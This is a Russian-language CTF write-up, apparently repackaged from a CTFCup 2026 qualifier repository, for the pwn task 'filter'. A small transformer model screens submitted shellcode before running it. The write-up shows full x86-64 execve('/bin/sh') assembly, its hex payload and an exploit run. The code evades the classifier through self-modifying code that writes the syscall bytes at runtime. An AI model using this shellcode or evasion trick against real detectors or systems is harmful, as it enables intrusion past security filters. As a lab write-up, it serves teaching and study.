# Разбор: filter

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7CF822232174CF6F`
> Repository: acisoru/ctfcup2026-quals
> Original path: pwn/filter/solve/WRITEUP.md
> Source: https://github.com/acisoru/ctfcup2026-quals/blob/a2b908b6fc9bcf44bf3aa8bad19b1932a167929c/pwn/filter/solve/WRITEUP.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** Ctfcup 2026 Quals
**Difficulty:** 

## Description

TCP-сервис читает шелл-код и прогоняет его через крошечный байтовый «трансформер»-фильтр. Код исполняется из RWX-буфера только если модель посчитала его безвредным (score ≤ 0). Протокол:

## Concept

TCP-сервис читает шелл-код и прогоняет его через крошечный байтовый «трансформер»-фильтр. Код исполняется из RWX-буфера только если модель посчитала его безвредным (score ≤ 0). Протокол:

## Objective

Reproduce the documented solution for Разбор: filter and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Что дано
- Фильтр
- Почему наивный шелл-код не проходит
- Обход

## Tools

python

## Phases

### analysis: Что дано

TCP-сервис читает шелл-код и прогоняет его через крошечный байтовый «трансформер»-фильтр. Код исполняется из RWX-буфера только если модель посчитала его безвредным (score ≤ 0). Протокол:

**Expected:** [4 байта длины little-endian][байты шелл-кода]     # длина ≤ 0x1000

### analysis: Фильтр

По filter.c + model.h модель — это один блок внимания: Если посмотреть на веса (или просто попробовать сервис), видно, что он детектирует: эмбеддинг «загорается» только на байтах 0f, cd, 05, 80, 34, relative-position bias тянет внимание каждой позиции на предыдущий байт, а FFN делает AND «предыдущий байт» и «текущий байт». В итоге срабатывает ровно на трёх биграммах: Любой шелл-код, где такая биграмма есть буквально, получает score +20 → отклонён.

Documented artifact:
x[i]    = E[byte[i]]                                  # эмбеддинг
s[i][j] = (Wq x[i])·(Wk x[j]) + relbias[i-j]          # каузальное окно, j in [i-W, i]
a[i]    = softmax(s[i])
ctx[i]  = Σ a[i][j] (Wv x[j])
h[i]    = relu(W1 · concat(x[i], ctx[i]) + b1)
logit[i]= w2 · h[i] + b2
score   = max_i logit[i]          # вредоносный, если score > 0

### analysis: Почему наивный шелл-код не проходит

На x86-64 вход в ядро — это одна из этих трёх инструкций, поэтому обычный пейлоад execve("/bin/sh") всегда содержит 0f 05 и отклоняется:

**Expected:** [*] guard verdict: score = 20.000
[!] the transformer flagged your code as MALICIOUS. Denied.

### analysis: Обход

Буфер с кодом замаплен PROT_READ|WRITE|EXEC, то есть код может переписать сам себя. Мы никогда не отправляем байты 0f 05, а вместо этого: 1. кладём в поток два безобидных байта-заглушки (90 90, то есть nop; nop); 2. в рантайме пишем поверх них 0f и затем 05 двумя отдельными записями, так что 0f и 05 нигде в отправленном коде не стоят рядом; 3. проваливаемся исполнением в эти байты, которые теперь декодируются как syscall. Статически модель видит там только 90 90, ставит score -10 и исполняет. Со

```asm
lea r8, [rip + patch]
    mov byte ptr [r8],     0x0f     ; пишем первый байт
    mov byte ptr [r8 + 1], 0x05     ; пишем второй байт

    xor eax, eax
    push rax                        ; терминатор "/bin/sh\0"
    mov rbx, 0x68732f6e69622f2f     ; "//bin/sh"
    push rbx
    mov rdi, rsp
    xor esi, esi
    xor edx, edx
    mov al, 0x3b                    ; __NR_execve
patch:
    .byte 0x90, 0x90                ; -> в рантайме становится `syscall`
    hlt
```

**Expected:** 4c8d052000000041c6000f41c640010531c05048bb2f2f62696e2f7368534889e731f631d2b03b9090f4

### analysis: Запуск

solve/exploit.py собирает пейлоад, проверяет, что он чист от биграмм, отправляет шелл-код с префиксом длины, затем через тот же сокет гонит шелл на cat /flag.txt.

```bash
python3 solve/exploit.py  
# [+] looks harmless to me. Executing...
# uid=...
# <REDACTED_FLAG>
```

## Source

- Repository: `acisoru/ctfcup2026-quals`
- Path: `pwn/filter/solve/WRITEUP.md`
- Commit: `a2b908b6fc9bcf44bf3aa8bad19b1932a167929c`
- URL: https://github.com/acisoru/ctfcup2026-quals/blob/a2b908b6fc9bcf44bf3aa8bad19b1932a167929c/pwn/filter/solve/WRITEUP.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
